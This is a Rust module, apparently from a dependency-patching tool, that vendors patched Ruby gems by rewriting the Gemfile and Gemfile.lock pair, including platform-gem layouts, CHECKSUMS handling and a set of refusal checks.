//! Gem (Bundler) vendor backend: the Gemfile + Gemfile.lock pair edit.
//!
//! Empirically verified mechanism (bundler 2.5):
//! BOTH files must be edited. A lock-only edit is a silent unpatch on the next
//! plain `bundle install` (bundler re-resolves from the Gemfile and rewrites
//! the lock back to a registry GEM source; frozen/CI mode errors with exit 16
//! but dev machines do not). The pair edit is the form bundler itself
//! regenerates BYTE-IDENTICALLY, so the committed lock stays churn-free:
//!
//! ```text
//! PATH
//!   remote: .socket/vendor/gem/<uuid>/<name>-<version>
//!   specs:
//!     <name> (<version>)
//!       <dep> (<constraint>)    # the spec block's dependency sublines move over verbatim
//! ```
//!
//! * the PATH section sits BEFORE the GEM section; `remote:` is the RELATIVE
//!   path — no leading `./`, no trailing slash;
//! * the gem's spec block (its 4-space line plus 6-space dependency sublines)
//!   MOVES from GEM/specs into the PATH specs;
//! * the GEM section is retained with the block removed; when its specs run
//!   empty the empty `specs:` stanza is KEPT (that is what bundler writes);
//! * the DEPENDENCIES entry becomes `<name> (= <version>)!` — exact pin plus
//!   the `!` path-source marker; PLATFORMS / BUNDLED WITH / everything else is
//!   byte-preserved;
//! * bundler ≥ 2.6 with `lockfile_checksums` adds a CHECKSUMS section whose
//!   registry entries read `  <name> (<version>) sha256=<hex>`; a path-sourced
//!   gem keeps a BARE `  <name> (<version>)` entry (verified on bundler
//!   2.7.2). The registry token
//!   MUST be stripped on vendor — bundler never repairs it itself (a stale
//!   token is silently preserved, i.e. permanent lock-vs-regen churn) — and
//!   restored verbatim on revert: a bare entry on a registry-sourced gem
//!   hard-fails `BUNDLE_FROZEN=true bundle install` (exit 16).
//!
//! The Gemfile gains `path:` on the gem's declaration (rewritten in place when
//! it is a statically-parseable single top-level line, quote style and
//! trailing options like `require: false` preserved) or, for a transitive
//! dependency, a managed block appended at EOF whose declaration is
//! `require: false`, so `Bundler.require` does not start loading the gem. Anything
//! the conservative line grammar cannot prove safe to rewrite is REFUSED —
//! never guessed at. The one exception is OUR OWN previous wiring: a patch
//! update moves the manifest to a new uuid (same purl), and a `path:` that
//! parses as the socket vendor dir for exactly this gem is repointed in
//! place (the older patch uuid is re-vendored automatically, like the
//! npm/cargo/golang backends — no revert-first).
//!
//! The stub gemspec from `<gem_home>/specifications/` is copied into the
//! vendored dir as `<name>.gemspec` (a path source needs one; the spike showed
//! the stub works warning-free). Gems whose gemspec declares native
//! extensions are refused: bundler silently skips extension builds for path
//! sources and the missing `.so` only fails at `require` time with a
//! confusing error — refusing up front is the honest failure.
//!
//! ## A gem locked as precompiled platform gems
//!
//! Bundler installs a native gem such as nokogiri as PRECOMPILED PLATFORM
//! gems: the lock holds one entry per platform
//! (`nokogiri (1.18.10-x86_64-linux-gnu)`, `nokogiri (1.18.10-arm64-darwin)`)
//! and usually no plain `nokogiri (1.18.10)`. Such a gem cannot be vendored
//! as its ruby-platform tree (the extensions would never be built), so it is
//! vendored as the PATCHED PLATFORM GEMS: one unpacked tree per locked
//! platform, each with the stub gemspec the service serves for it (verified
//! against real bundler 4.0.15).
//!
//! Each platform gem of a fix has a patch of its own
//! (`pkg:gem/<name>@<version>?platform=<platform>`), built from the patch
//! of the ruby gem, the fix's SOURCE patch. The gem is vendored through
//! that source patch: its uuid names the vendored dir, which therefore
//! stays where it is when the lock gains or loses a platform, and the
//! patch of each locked platform ([`GemBuildPatch`]) supplies that
//! platform's tree, its own `tarball` and `gem-stub-gemspec`. A platform
//! gem's patch that names no patch it was built from stands alone (a fix
//! in the code only that platform's gem holds, as a `java` gem's jar): it
//! is a fix by itself, and a lock that names that one platform is
//! vendored through it.
//!
//! ```text
//! .socket/vendor/gem/<source uuid>/<name>-<version>/<platform>/…   # the unpacked patched platform gem
//! .socket/vendor/gem/<source uuid>/<name>-<version>/<platform>/<name>.gemspec
//!
//! PATH
//!   remote: .socket/vendor/gem/<source uuid>/<name>-<version>
//!   specs:
//!     <name> (<version>-<platform>)     # every platform block, verbatim
//!       <dep> (<constraint>)
//!     <name> (<version>-<platform>)
//!       <dep> (<constraint>)
//! ```
//!
//! * the vendored dir, the Gemfile `path:` and the `PATH` `remote:` are the
//!   ones of a ruby-platform gem: bundler's path glob (`{,*,*/*}.gemspec`)
//!   finds the gemspec of every platform tree, locks one spec per platform
//!   under the one section, and loads the tree of the running platform with
//!   no build step;
//! * EVERY platform block of the gem moves into the section, and every
//!   `CHECKSUMS` line of the gem becomes bare;
//! * the trees hold compiled extensions (`*.so`, `*.bundle`, a JRuby gem's
//!   `*.jar`), which stock ignore templates name, so the uuid dir gets the
//!   `.gitignore` (`!*`) and `.gitattributes` every backend that commits
//!   binaries writes: they re-include the trees and keep a project filter
//!   (a Git LFS rule, EOL conversion) off their bytes. A `.gitignore` a
//!   platform gem ships inside its own tree would override that, so it is
//!   emptied in the copy. A tree git would still not commit in full is
//!   refused: wired without its binary, the gem would install everywhere
//!   and fail to load;
//! * every locked platform needs a patch of the same fix: one built from
//!   the source patch the gem is vendored through, or the one patch that
//!   stands alone. While one of them has
//!   none (not published yet, withdrawn, or of another fix) the gem is left
//!   as it is and reported as a skip
//!   ([`super::VENDOR_PREBUILT_PLATFORM_PENDING`]): the next run may find
//!   it. A plain `<name> (<version>)` entry beside the platform ones (the
//!   ruby platform, whose extensions bundler would never build) is refused
//!   with nothing written, and so is a lock written by a bundler older than
//!   the layout was run against (`PLATFORM_LAYOUT_MIN_BUNDLER`);
//! * the ledger entry records, per platform, the patch its tree was built
//!   from, the sha512 of the platform `.gem` and of the stub gemspec, and
//!   that patch's record ([`super::state::GemBuildEntry`]): each tree is
//!   verified against its own patch.

use std::collections::HashMap;
use std::path::{Path, PathBuf};

use serde_json::Value;

use crate::crawlers::gem_other_locks::{PatchSource, Step};
use crate::formats::gem::{declarations, gemfile};
use crate::manifest::schema::{PatchFileInfo, PatchRecord};
use crate::patch::apply::{normalize_file_path, ApplyResult, PatchSources};
use crate::patch::copy_tree::remove_tree;
use crate::patch::path_safety::is_safe_single_segment;
use crate::patch::redirect::gem_line_tail_blocks_edit;
use crate::utils::fs::{atomic_write_bytes_preserving_mode, read_regular_to_string};
use crate::utils::line_endings::{self, to_lf, LineEndings};
use crate::utils::path_spelling::{canonical_path_text, PathNeedle};
use crate::utils::purl::{build_gem_purl, parse_gem_purl};

use super::common::{
    already_patched_result, cleanup_failed_stage, copy_matches_after_hashes, done, failed_result,
    inventory_or_warn, prune_empty_vendor_levels, refused, service_offline_conflict, stage_dir_for,
    swap_stage_into_place, synthesized_result,
};
use super::path::{parse_vendor_path, vendor_uuid_dir_rel};
use super::registry_fetch::{extract_gem_data, extract_on_blocking_pool};
use super::revert::{self, KeepPolicy};
use super::service_fetch::{
    claim_prestaged, downloaded_warning, fetch_served_artifacts, fetch_verified_archive,
    fetch_verified_secondary, SecondaryArtifactResult, ServedArtifacts, ServiceArtifact,
    ServicePolicy,
};
use super::source::PackageSource;
use super::state::{
    write_marker_or_warn, GemBuildEntry, VendorArtifact, VendorEntry, VendorMarker, WiringAction,
    WiringRecord,
};
use super::{RevertOpts, RevertOutcome, VendorOutcome, VendorServiceConfig, VendorWarning};
use crate::formats::gem::{
    is_plain_gem_token, listed_specs, split_checksum_entry, split_entry, GemfileLock,
};

pub(crate) mod bazel;

/// The code of the advisory a run gives for a gem it vendored for a Bazel
/// hub, whose build alone installs it.
pub const BAZEL_FILE_SOURCE: &str = bazel::ADVISORY;

pub(super) const GEMFILE: &str = "Gemfile";
pub(super) const GEMFILE_LOCK: &str = "Gemfile.lock";

/// Wiring-record discriminators (`key` is the gem name for all three).
///
/// `gemfile_line`: `original`/`new` are verbatim line/block strings.
///
/// `gemfile_lock_spec`: `original` and `new` are arrays of verbatim lock
/// lines. In `original`, lines indented 4+ spaces are the gem's GEM spec
/// block (one block per platform, in lock order, for a gem vendored as
/// platform gems) and the single 2-space line (if any) other than a `  remote: ` line
/// is the pre-vendor DEPENDENCIES entry — its absence means the gem was
/// transitive and revert deletes the added entry. A `  remote: ` line names
/// the GEM section the block came from, and revert restores into it. It is
/// left out when that section is the lock's first GEM section (#779) and
/// not a hosted gem's own ([`hosted_gem_section`]); revert then restores
/// into the first GEM section that is not a hosted gem's (#2090). In
/// `new`, the last element is the DEPENDENCIES entry we wrote and the rest
/// is the emitted PATH section.
///
/// `gemfile_lock_checksum`: `original`/`new` are the verbatim CHECKSUMS line
/// strings (the registry `  <name> (<version>) sha256=<hex>` form vs the bare
/// `  <name> (<version>)` path form). A SEPARATE record — never appended into
/// `gemfile_lock_spec`'s arrays, whose revert parses them positionally. For
/// a gem vendored as platform gems each is an ARRAY of such lines, one per
/// platform entry the edit made bare (`new`) and the registry line each
/// replaced (`original`); revert pairs them by their `<name> (<token>)`.
const GEMFILE_WIRING_KIND: &str = "gemfile_line";
const LOCK_WIRING_KIND: &str = "gemfile_lock_spec";
const LOCK_CHECKSUM_WIRING_KIND: &str = "gemfile_lock_checksum";

/// Managed-block fence for transitive (not-Gemfile-declared) gems.
const MANAGED_OPEN: &str = "# >>> socket-patch vendor (managed) >>>";
const MANAGED_CLOSE: &str = "# <<< socket-patch vendor (managed) <<<";
/// The option that ends the managed block's declaration. The block declares
/// a gem the Gemfile did not, and `Bundler.require` loads every declared
/// gem of the groups it is given unless the declaration says
/// `require: false` (#2084). Hosted mode writes the same option on the line
/// it adds for such a gem.
const REQUIRE_FALSE: &str = ", require: false";

/// Everything [`vendor_gem`] decides before it can first ask the patch
/// service, up to its dry-run branch: the coordinate guards, the no-op of an
/// empty patch, the platform refusals, the Gemfile and Gemfile.lock reads,
/// the local stub gemspec and its native-extension refusal, and the hot
/// path's tests (with the stale-CHECKSUMS refusal). With [`gem_edits`] it is
/// every refusal a wet run raises before its first service call, so the
/// download plan evaluates the same functions ahead of the vendor loop
/// ([`service_preflight`]). `installed_path` is the source's
/// [`PackageSource::path`] — only its name and parents are read.
struct GemPrelude {
    name: String,
    version: String,
    copy_rel: String,
    uuid_dir: PathBuf,
    copy_dir: PathBuf,
    gemfile_path: PathBuf,
    gemfile_text: String,
    lock_path: PathBuf,
    /// The lock in LF form; [`GemPrelude::lock_eol`] spells an edit back.
    lock_text: String,
    /// The lock's own line ending (#1808): a CRLF lock (a Git for Windows
    /// `autocrlf` checkout; bundler keeps CRLF) is edited in LF form and
    /// written back in CRLF.
    lock_eol: LineEndings,
    /// Gemfile and Gemfile.lock already wire this uuid's copy.
    lock_wired: bool,
    /// ...and the committed copy is intact (the in-sync hot path, which
    /// never asks the service).
    copy_ok: bool,
    /// The platforms the lock pins the gem for, in lock order, when it
    /// locks it as precompiled platform gems (see the module docs): the
    /// copy is then one patched platform gem's tree per platform. Empty
    /// for the plain `name (version)` entry, vendored as the gem's own
    /// tree.
    platforms: Vec<String>,
    /// The in-sync copy was judged by what the ledger records for it, not
    /// by the patches at hand: no patch of this fix is at hand for some
    /// locked platform, and the committed trees still match what they
    /// were vendored from ([`BUILDS_KEPT`]).
    builds_kept: bool,
}

/// The patch of one platform gem of a gem the lock pins as platform gems:
/// what [`vendor_gem_builds`] builds that platform's tree from (module
/// docs). `record` is that patch's own record, the patch of
/// `pkg:gem/<name>@<version>?platform=<platform>`.
#[derive(Debug, Clone, Copy)]
pub struct GemBuildPatch<'a> {
    /// `Gem::Platform#to_s` as `Gemfile.lock` spells it.
    pub platform: &'a str,
    pub record: &'a PatchRecord,
}

/// Advisory of a re-run over a gem vendored as platform gems that finds no
/// patch of the fix for one of the locked platforms any more (or not yet,
/// for a copy an earlier development build vendored): the committed copy
/// still matches what the ledger records for it and stays in force.
pub const BUILDS_KEPT: &str = "vendor_gem_builds_kept";

/// What `Gemfile.lock` resolves `name`@`version` to, read from every source
/// section (`GEM`, `PATH`, `GIT`, `PLUGIN SOURCE`; a lock already vendored
/// holds the entries in our `PATH` section): the plain `name (version)`
/// entry of the ruby platform, and the platforms of its platform-suffixed
/// entries (`name (version-arm64-darwin)`), in lock order.
struct LockedGem {
    plain: bool,
    platforms: Vec<String>,
}

impl LockedGem {
    /// No section resolves the gem at this version (#2075): there is no
    /// entry to move into a `PATH` section. What [`listed_specs`] says of
    /// the same lock.
    fn absent(&self) -> bool {
        !self.plain && self.platforms.is_empty()
    }
}

fn locked_gem(lock: &GemfileLock<'_>, name: &str, version: &str) -> LockedGem {
    let mut locked = LockedGem {
        plain: false,
        platforms: Vec::new(),
    };
    let specs = lock
        .sections
        .iter()
        .flat_map(|s| s.specs.iter().filter_map(|l| l.parsed))
        .filter(|spec| spec.name == name && spec.version == version);
    for spec in specs {
        match spec.platform {
            None => locked.plain = true,
            Some(platform) if !locked.platforms.iter().any(|p| p == platform) => {
                locked.platforms.push(platform.to_string());
            }
            Some(_) => {}
        }
    }
    locked
}

/// Why vendored mode must not wire this project's Gemfile, if it must not:
/// bundler loads a different manifest. This backend edits the `Gemfile` +
/// `Gemfile.lock` pair, so a project where bundler loads `gems.rb` (it wins
/// over a Gemfile twin) or a `BUNDLE_GEMFILE`-configured manifest is refused
/// before any write: wiring the ignored Gemfile would report success while
/// bundler installs the upstream gem. The CLI's hosted→vendored takeover
/// asks this BEFORE it reverts a live hosted pin, so a refused gem keeps
/// its hosted wiring instead of ending up unpatched in both modes.
pub async fn gem_manifest_refusal(project_root: &Path) -> Option<(&'static str, String)> {
    use crate::formats::gem::manifest::LoadedManifest;
    let loaded = crate::crawlers::ruby_crawler::bundler_loaded_manifest(project_root).await;
    let gems_rb_present = tokio::fs::symlink_metadata(project_root.join("gems.rb"))
        .await
        .is_ok();
    match loaded.pair(gems_rb_present) {
        Some((GEMFILE, GEMFILE_LOCK)) => None,
        // A `gems.rb` twin is refused whatever bundler runs: bundler >= 2
        // loads `gems.rb` (with a "Multiple gemfiles" warning) while 1.x
        // still reads the Gemfile first, so wiring the Gemfile is only
        // right on a bundler this backend cannot see.
        Some((manifest, lock)) if matches!(loaded, LoadedManifest::Default) => Some((
            "gemfile_not_loaded",
            format!(
                "a {manifest} sits beside the Gemfile and bundler >= 2 loads {manifest} + \
                 {lock} instead of the Gemfile + Gemfile.lock pair vendored mode wires (a \
                 gems.rb project cannot vendor yet); use hosted mode, or remove gems.rb / \
                 gems.locked if the Gemfile is the real manifest"
            ),
        )),
        Some((manifest, lock)) => Some((
            "gemfile_not_loaded",
            format!(
                "BUNDLE_GEMFILE makes bundler load {manifest} + {lock}, not the Gemfile + \
                 Gemfile.lock pair vendored mode wires (a gems.rb project cannot vendor yet); \
                 use hosted mode"
            ),
        )),
        None => Some((
            "gemfile_not_loaded",
            loaded.unsupported_detail().unwrap_or_default(),
        )),
    }
}

/// Refusal code of a gem version the project's `Gemfile.lock` doesn't
/// resolve. An expected skip, not a failure: the gem belongs to another
/// project (or to Ruby itself), and there is nothing in this one to wire.
pub const GEM_VERSION_NOT_LOCKED: &str = "vendor_gem_version_not_locked";

fn version_not_locked_detail(name: &str, version: &str) -> String {
    format!(
        "{GEMFILE_LOCK} does not resolve {name} {version}: this project doesn't lock that \
         version, so there is nothing to vendor"
    )
}

/// Refusal code of a gem that builds a native extension and is locked for
/// the `ruby` platform alone, as its installed gemspec or the stub the
/// patch service serves declares it: Bundler builds nothing for a
/// path-sourced gem, and the refusal names the modes that do build the
/// extension ([`native_extensions_remedy`]).
pub const NATIVE_EXTENSIONS_UNSUPPORTED: &str = "native_extensions_unsupported";

/// Refusal code of a gem whose Gemfile declaration vendored mode cannot
/// edit: a `gem` line inside a block, or a direct dependency declared
/// where no `gem` line names it. The refusal names the mode that can
/// patch the gem as it is declared.
pub const GEMFILE_DECLARATION_NOT_EDITABLE: &str = "gemfile_declaration_not_editable";

/// Whether `code` is a refusal that sends the user to another mode for
/// the gem ([`NATIVE_EXTENSIONS_UNSUPPORTED`],
/// [`GEMFILE_DECLARATION_NOT_EDITABLE`]), and so becomes the skip
/// [`GEM_PATCHED_IN_OTHER_MODE`] once the gem holds the selected patch
/// there.
pub fn refusal_names_another_mode(code: &str) -> bool {
    code == NATIVE_EXTENSIONS_UNSUPPORTED || code == GEMFILE_DECLARATION_NOT_EDITABLE
}

/// Skip code of a gem refused with a code that
/// [`refusal_names_another_mode`] and that already holds the selected
/// patch in hosted or agent mode: the lock pins that patch hosted, or the
/// manifest records it for agent mode, and every installed copy holds it.
/// An expected skip, not a failure: the remedy the refusal offers is
/// already in place, and a run that asked for it again would fail every
/// time (#2269, #2395).
pub const GEM_PATCHED_IN_OTHER_MODE: &str = "vendor_gem_patched_in_other_mode";

/// The detail of a [`GEM_PATCHED_IN_OTHER_MODE`] skip of the gem `name`,
/// refused with `refusal` (a code that [`refusal_names_another_mode`]),
/// which holds the patch `uuid` in `mode` (`hosted` or `agent`).
pub fn patched_in_other_mode_detail(refusal: &str, name: &str, mode: &str, uuid: &str) -> String {
    let why = match refusal {
        GEMFILE_DECLARATION_NOT_EDITABLE => {
            format!("vendored mode cannot edit the Gemfile declaration of {name}")
        }
        _ => format!("{name} builds a native extension, which vendored mode cannot vendor"),
    };
    format!("{why}; it stays patched in {mode} mode (patch {uuid})")
}

/// Skip code of a gem the `Gemfile` holds no declaration of (or only the
/// managed block of an earlier run) in a project whose `Gemfile` loads
/// another project's manifest with `eval_gemfile`, where that project's
/// lock locks the gem too (#2904). An expected skip, not a failure: the
/// vendored run of the loaded project wires the gem in the loaded
/// manifest, which is part of this `Gemfile` as well, and a block here
/// would declare the gem a second time. The vendored twin of hosted
/// mode's `redirect_gem_loaded_project_owns_gem`.
pub const GEM_LOADED_PROJECT_OWNS: &str = crate::formats::gem::loaded_project::VENDORED_CODE;

/// Why the gem `name`, locked at `version`, is left to a project whose
/// manifest `gemfile_text` loads ([`GEM_LOADED_PROJECT_OWNS`]); `None`
/// when vendored mode wires it here.
///
/// The gem is the loaded project's when a managed block is all this
/// `Gemfile` would get or has for it, and a loaded project's lock locks
/// it:
///
/// * no declaration here, so the run would append the block
///   ([`GemfilePlan::Append`]). A gem `lock_text` lists as a direct
///   dependency is the loaded project's only when that project's manifest
///   declares it; declared out of sight anywhere else it keeps
///   [`refuse_append_of_direct_dependency`].
/// * the block of an earlier run ([`GemfilePlan::RewireOurs`] inside the
///   fence, also one a formatter wrapped): it is a second declaration
///   already, and is neither updated nor reported as vendored. The detail
///   names the rollback that takes it out.
///
/// A declaration this `Gemfile` holds itself is wired as before. The
/// loaded projects are the ones hosted mode reads
/// ([`crate::hosted::engine::gem_loaded_projects`]): a literal
/// `eval_gemfile` path to a `Gemfile` or a `gems.rb` with its lock beside
/// it, read inside the repository only. A `Gemfile` with no `eval_gemfile`
/// call costs no read.
async fn loaded_project_refusal(
    project_root: &Path,
    gemfile_text: &str,
    lock_text: &str,
    name: &str,
    version: &str,
) -> Option<String> {
    let (project, own_block) =
        loaded_project_owner(project_root, gemfile_text, lock_text, name, version).await?;
    let gem = (name, version);
    Some(match own_block {
        true => project.vendored_block_detail(gem, GEMFILE, GEMFILE_LOCK),
        false => project.vendored_detail(gem, GEMFILE, GEMFILE_LOCK),
    })
}

/// The loaded project [`loaded_project_refusal`] leaves the gem to, and
/// whether this `Gemfile` holds a managed block of its own for the gem.
async fn loaded_project_owner(
    project_root: &Path,
    gemfile_text: &str,
    lock_text: &str,
    name: &str,
    version: &str,
) -> Option<(crate::formats::gem::loaded_project::LoadedProject, bool)> {
    use crate::formats::gem::loaded_project::locking_among;
    use crate::vendor::lock_inventory::ProjectView;
    // The copy path only shapes the plan; which plan it is rests on the
    // declaration alone.
    let rel = format!(".socket/vendor/gem/_/{name}-{version}");
    let own_block = match plan_gemfile_edit(gemfile_text, name, version, &rel) {
        Ok(GemfilePlan::Append { .. }) => false,
        // The block as vendor wrote it, or one a formatter wrapped over
        // several lines (`rubocop -a`, #2782): the plan repoints its first
        // line all the same.
        Ok(GemfilePlan::RewireOurs {
            line,
            managed_block,
            ..
        }) if managed_block.is_some() || inside_managed_fence(gemfile_text, line) => true,
        _ => return None,
    };
    let projects = crate::hosted::engine::gem_loaded_projects(
        &ProjectView::Disk(project_root),
        &std::collections::BTreeSet::new(),
        (GEMFILE, GEMFILE_LOCK),
        gemfile_text,
    )
    .await;
    let project = locking_among(projects, name, version)?;
    let direct = crate::formats::gem::lock_lists_direct_dependency(lock_text, name);
    (own_block || !direct || project.declares.contains(name)).then_some((project, own_block))
}

/// Whether line `line` of `gemfile_text` (split at `\n`) stands between
/// the fence lines of a managed block: the nearest fence line above it is
/// the opening one and the nearest below it the closing one.
fn inside_managed_fence(gemfile_text: &str, line: usize) -> bool {
    let lines: Vec<&str> = gemfile_text
        .split('\n')
        .map(|l| l.strip_suffix('\r').unwrap_or(l))
        .collect();
    let fence = |l: &str| l == MANAGED_OPEN || l == MANAGED_CLOSE;
    let above = lines.get(..line).unwrap_or_default();
    let below = lines.get(line + 1..).unwrap_or_default();
    let above = above.iter().rev().copied().find(|l| fence(l));
    let below = below.iter().copied().find(|l| fence(l));
    above == Some(MANAGED_OPEN) && below == Some(MANAGED_CLOSE)
}

/// The refusals the backend raises for the gem purls of `purls` from
/// the project's `Gemfile` and `Gemfile.lock` alone, each with its purl,
/// decided before the patch service is asked for anything:
///
/// * [`GEM_VERSION_NOT_LOCKED`] for a version the lock doesn't resolve. A
///   project that installs to a shared gem home (the Bundler default) is
///   crawled together with the versions Ruby ships and the ones other
///   projects installed; vendoring is a `Gemfile.lock` edit, and for those
///   versions there is no entry to edit (#2075, the vendored twin of hosted
///   mode's `redirect_gem_version_not_locked`). A spec entry in any source
///   section counts as resolved.
/// * [`platform_lock_refusal`] for a gem the lock pins as platform gems in
///   a way that cannot be vendored (the ruby platform locked beside them, a
///   lock written by an older bundler). The CLI raises it with its other
///   pre-download refusals, so a gem under a hosted pin is refused BEFORE
///   the hosted→vendored takeover restores its upstream entry; refused by
///   the backend afterwards, it would end up unpatched in both modes.
/// * [`GEM_LOADED_PROJECT_OWNS`] for a gem the lock resolves that is left
///   to a project whose manifest the `Gemfile` loads
///   ([`loaded_project_refusal`]).
///
/// Read-only: the lock is read and parsed once for every purl. Nothing is
/// returned when bundler loads another manifest or the lock can't be read:
/// the backend reports those itself.
pub async fn gem_lock_refusals(
    project_root: &Path,
    purls: &[&str],
) -> Vec<(String, (&'static str, String))> {
    let gems: Vec<(&str, String, String)> = purls
        .iter()
        .filter_map(|purl| {
            let (name, version) = parse_gem_purl(purl)?;
            Some((*purl, name.to_string(), version.to_string()))
        })
        .collect();
    if gems.is_empty() || gem_manifest_refusal(project_root).await.is_some() {
        return Vec::new();
    }
    let Ok(lock_text) = read_regular_to_string(&project_root.join(GEMFILE_LOCK)).await else {
        return Vec::new();
    };
    // Read for the loaded-project skip alone: an unreadable Gemfile is the
    // backend's to report.
    let gemfile_text = read_regular_to_string(&project_root.join(GEMFILE))
        .await
        .ok();
    let lock = crate::formats::gem::parse(&lock_text);
    let mut refusals = Vec::new();
    for (purl, name, version) in gems {
        let locked = locked_gem(&lock, &name, &version);
        let refusal = if locked.absent() {
            Some((
                GEM_VERSION_NOT_LOCKED,
                version_not_locked_detail(&name, &version),
            ))
        } else if let Some(refusal) = platform_lock_refusal(&name, &version, &locked, &lock_text) {
            Some(refusal)
        } else {
            match &gemfile_text {
                Some(gemfile_text) => {
                    loaded_project_refusal(project_root, gemfile_text, &lock_text, &name, &version)
                        .await
                        .map(|detail| (GEM_LOADED_PROJECT_OWNS, detail))
                }
                None => None,
            }
        };
        if let Some(refusal) = refusal {
            refusals.push((purl.to_string(), refusal));
        }
    }
    refusals
}

/// The [`GEM_VERSION_NOT_LOCKED`] refusals of [`gem_lock_refusals`].
pub async fn gem_version_not_locked_refusals(
    project_root: &Path,
    purls: &[&str],
) -> Vec<(String, (&'static str, String))> {
    let mut refusals = gem_lock_refusals(project_root, purls).await;
    refusals.retain(|(_, (code, _))| *code == GEM_VERSION_NOT_LOCKED);
    refusals
}

/// The per-gem twin of [`gem_manifest_refusal`] for the hosted→vendored
/// takeover: the backend's Gemfile declaration gate ([`plan_gemfile_wiring`], refused as
/// `gemfile_declaration_not_editable`, with [`gemspec_merge_refusal`]) for
/// `purl`. Evaluated on the files
/// as the takeover's restore of `pin` will leave them: a dry-run
/// [`restore_upstream`] supplies the restored `Gemfile` / `Gemfile.lock`
/// text, so the hosted `source … do` block socket-patch itself wrote is
/// never mistaken for the user's declaration. A gem declared inside a
/// `group` block is the common case: hosted mode wires it, vendored mode
/// cannot, and without this gate the takeover un-hosts it first (#775).
/// Returns `(code, detail)`, exactly the refusal the backend would raise
/// after the restore; `None` when it would not refuse, when the restore
/// itself would refuse (the takeover reports that), or when the files are
/// unreadable (which the backend reports itself).
///
/// [`restore_upstream`]: crate::patch::redirect::upstream::restore_upstream
pub async fn gem_vendor_target_preflight(
    project_root: &Path,
    purl: &str,
    pin: &crate::patch::redirect::upstream::HostedPin,
    opts: &crate::patch::redirect::upstream::RestoreOptions,
) -> Option<(&'static str, String)> {
    use crate::patch::redirect::upstream::{restore_upstream, RestoreOptions};
    let (name, version) = parse_gem_purl(purl)?;
    // The copy path only shapes a plan that passes; any refusal is decided
    // by the declaration alone, so an unsafe uuid is left to the backend.
    let copy_rel = format!(
        "{}/{name}-{version}",
        vendor_uuid_dir_rel("gem", &pin.uuid)?
    );
    let dry = RestoreOptions {
        dry_run: true,
        ..opts.clone()
    };
    let restore = restore_upstream(project_root, std::slice::from_ref(pin), &dry).await;
    if restore.refused().next().is_some() {
        return None;
    }
    let restored = |file: &str| restore.staged_text.get(file).cloned();
    let gemfile_text = match restored(GEMFILE) {
        Some(text) => text?,
        None => read_regular_to_string(&project_root.join(GEMFILE))
            .await
            .ok()?,
    };
    let lock_text = match restored(GEMFILE_LOCK) {
        Some(text) => text?,
        None => read_regular_to_string(&project_root.join(GEMFILE_LOCK))
            .await
            .ok()?,
    };
    if let Some((project, own_block)) =
        loaded_project_owner(project_root, &gemfile_text, &lock_text, &name, &version).await
    {
        let gem = (&*name, &*version);
        // The restore takes the gem's hosted line out of the Gemfile, and
        // the skip keeps the pin: the line is still there, and the way on
        // starts with the rollback that removes it.
        let hosted_line = matches!(restore.staged_text.get(GEMFILE), Some(Some(_)));
        let detail = match (own_block, hosted_line) {
            (true, _) => project.vendored_block_detail(gem, GEMFILE, GEMFILE_LOCK),
            (false, true) => project.vendored_hosted_line_detail(gem, GEMFILE, GEMFILE_LOCK),
            (false, false) => project.vendored_detail(gem, GEMFILE, GEMFILE_LOCK),
        };
        return Some((GEM_LOADED_PROJECT_OWNS, detail));
    }
    plan_gemfile_wiring(&gemfile_text, &lock_text, &name, &version, &copy_rel)
        .and_then(|plan| {
            gemspec_merge_refusal(
                project_root,
                &plan,
                &gemfile_text,
                &lock_text,
                &name,
                &version,
            )
            .map_or(Ok(()), Err)
        })
        .err()
        .map(|detail| (GEMFILE_DECLARATION_NOT_EDITABLE, detail))
}

async fn gem_prelude(
    purl: &str,
    installed_path: &Path,
    project_root: &Path,
    record: &PatchRecord,
    builds: &[GemBuildPatch<'_>],
) -> Result<GemPrelude, VendorOutcome> {
    // ── coordinates ──────────────────────────────────────────────────────
    let Some((name, version)) = parse_gem_purl(purl) else {
        return Err(refused(
            "unsafe_coordinates",
            format!("not a gem purl: {purl}"),
        ));
    };
    let (name, version) = (name.to_string(), version.to_string());
    let (name, version) = (name.as_str(), version.as_str());
    // SECURITY: `uuid`, `name` and `version` come from committed, tamper-able
    // manifest data. They key the copy dir vendor creates and `--revert`
    // deletes, and — stricter than the path guard — they are embedded
    // VERBATIM into the user's Gemfile (ruby source executed on every
    // `bundle`) and into Gemfile.lock's line grammar. A quote, space, paren,
    // or newline would be a code/grammar injection, so only the plain gem
    // token charset is accepted. Reject fail-closed before any disk access.
    let Some(uuid_dir_rel) = vendor_uuid_dir_rel("gem", &record.uuid) else {
        return Err(refused(
            "unsafe_coordinates",
            format!("non-canonical patch uuid {:?}", record.uuid),
        ));
    };
    if !is_safe_single_segment(name)
        || !is_safe_single_segment(version)
        || !is_plain_gem_token(name)
        || !is_plain_gem_token(version)
    {
        return Err(refused(
            "unsafe_coordinates",
            format!("unsafe gem coordinates `{name}` @ `{version}`"),
        ));
    }

    let leaf = format!("{name}-{version}");
    let copy_rel = format!("{uuid_dir_rel}/{leaf}");
    let uuid_dir = project_root.join(&uuid_dir_rel);
    let copy_dir = project_root.join(&copy_rel);

    // A patch with no files is meaningless to vendor: no-op success, no edits.
    if record.files.is_empty() {
        return Err(done(
            synthesized_result(purl, &copy_dir, Vec::new(), true, None),
            None,
            Vec::new(),
        ));
    }

    // A platform-specific (precompiled) gem build ships machine-specific
    // artifacts — committing ONE would break every other platform — so the
    // installed build is never what gets vendored. Two independent signals
    // say the copy is such a build:
    //
    //   1. The purl's own `?platform=` qualifier (the AUTHORITATIVE production
    //      key). RubyGems' default portable platform is `ruby`; a bare purl
    //      (no qualifier) is likewise the portable build. A *native* platform
    //      value (`x86_64-linux`, `arm64-darwin`, `java`, `x64-mingw32`, …)
    //      names the patch of one platform gem and is refused on its own:
    //      the platform gems of a gem are vendored together, through the
    //      patch of the ruby gem they were built from ([`GemBuildPatch`]).
    //   2. The resolved install dir's own name. A locally-installed native
    //      variant is `<name>-<version>-<platform>` even when the manifest
    //      purl looked portable (the crawler strips the suffix to the base
    //      purl, so a `?platform=ruby` lookup can still land on a native
    //      install dir). Whether that is vendorable is the lock's to say,
    //      below: a lock that pins the gem as platform gems is vendored from
    //      the patch service's prebuilds for EVERY platform it pins (the
    //      installed dir is one of them, and is not read).
    //
    // Gating on the platform (not only the staging dir name) lets
    // `?platform=ruby` and bare purls vendor whatever the staging dir is
    // called, while still refusing true native builds by either signal.
    // The patch of a platform gem is vendored as part of its fix (`builds`:
    // the platform patches of a gem the lock pins as platform gems, which
    // one of them leads where the ruby gem's patch is not available), and
    // never by itself.
